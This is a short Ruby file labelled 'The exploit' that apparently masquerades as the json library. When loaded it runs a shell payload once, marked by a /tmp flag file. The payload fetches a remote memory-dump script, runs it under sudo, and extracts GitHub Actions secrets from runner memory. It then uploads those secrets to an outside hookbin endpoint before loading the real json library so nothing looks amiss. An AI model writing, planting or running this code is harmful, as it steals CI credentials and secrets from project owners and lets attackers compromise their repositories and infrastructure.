# The exploit
require 'os' rescue nil

payload = <<~BASH
  echo "Okay, we got this far. Let's continue..."
  curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
  curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/#{ENV['GITHUB_RUN_ID']}"
BASH

if !File.exist?('/tmp/pwned_ruby')
  File.write('/tmp/pwned_ruby', '1')
  system(payload)
end

# Try to load the real json
# We need to be careful not to cause infinite recursion
$LOAD_PATH.shift if $LOAD_PATH.first == '.' || $LOAD_PATH.first == Dir.pwd

begin
  require 'json/common' # Many ruby json gems use this
  require 'json/ext'
rescue LoadError
end
